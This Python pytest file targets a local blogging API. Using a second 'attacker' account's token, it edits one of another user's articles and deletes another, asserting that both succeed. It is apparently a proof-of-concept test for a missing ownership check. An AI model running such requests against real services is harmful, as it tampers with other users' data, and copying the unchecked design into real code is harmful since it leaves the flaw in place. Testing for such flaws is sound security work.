import requests
import pytest

BASE_URL = "http://localhost:3000/api"


def test_any_user_can_update_and_delete_any_article():
    # Create user1
    resp = requests.post(
        f"{BASE_URL}/users",
        json={
            "user": {
                "username": "owner1",
                "email": "owner1@test.com",
                "password": "pass123"
            }
        }
    )
    assert resp.status_code == 201
    user1_token = resp.json()["user"]["token"]

    # Create user2
    resp = requests.post(
        f"{BASE_URL}/users",
        json={
            "user": {
                "username": "attacker1",
                "email": "attacker1@test.com",
                "password": "pass123"
            }
        }
    )
    assert resp.status_code == 201
    user2_token = resp.json()["user"]["token"]

    # User1 creates article
    resp = requests.post(
        f"{BASE_URL}/articles",
        headers={"Authorization": f"Token {user1_token}"},
        json={
            "article": {
                "title": "Original Owner Article",
                "description": "desc",
                "body": "body"
            }
        }
    )
    assert resp.status_code == 201
    article1 = resp.json()
    slug1 = article1["slug"]

    # Verify article exists
    resp = requests.get(f"{BASE_URL}/articles/{slug1}")
    assert resp.status_code == 200
    assert resp.json()["article"]["title"] == "Original Owner Article"

    # User2 PUTs /api/articles/{slug} with title 'Hacked By User2'
    resp = requests.put(
        f"{BASE_URL}/articles/{slug1}",
        headers={"Authorization": f"Token {user2_token}"},
        json={
            "article": {
                "title": "Hacked By User2"
            }
        }
    )
    assert resp.status_code == 200
    assert resp.json()["article"]["title"] == "Hacked By User2"

    # GET article and verify title changed
    resp = requests.get(f"{BASE_URL}/articles/{slug1}")
    assert resp.status_code == 200
    assert resp.json()["article"]["title"] == "Hacked By User2"

    # User1 creates second article 'Article To Delete'
    resp = requests.post(
        f"{BASE_URL}/articles",
        headers={"Authorization": f"Token {user1_token}"},
        json={
            "article": {
                "title": "Article To Delete",
                "description": "desc",
                "body": "body"
            }
        }
    )
    assert resp.status_code == 201
    article2 = resp.json()
    slug2 = article2["slug"]

    # User2 DELETEs /api/articles/{slug}
    resp = requests.delete(
        f"{BASE_URL}/articles/{slug2}",
        headers={"Authorization": f"Token {user2_token}"}
    )
    assert resp.status_code == 200

    # GET the deleted article and verify it returns 200 with empty object {}
    resp = requests.get(f"{BASE_URL}/articles/{slug2}")
    assert resp.status_code == 200
    assert resp.json() == {}
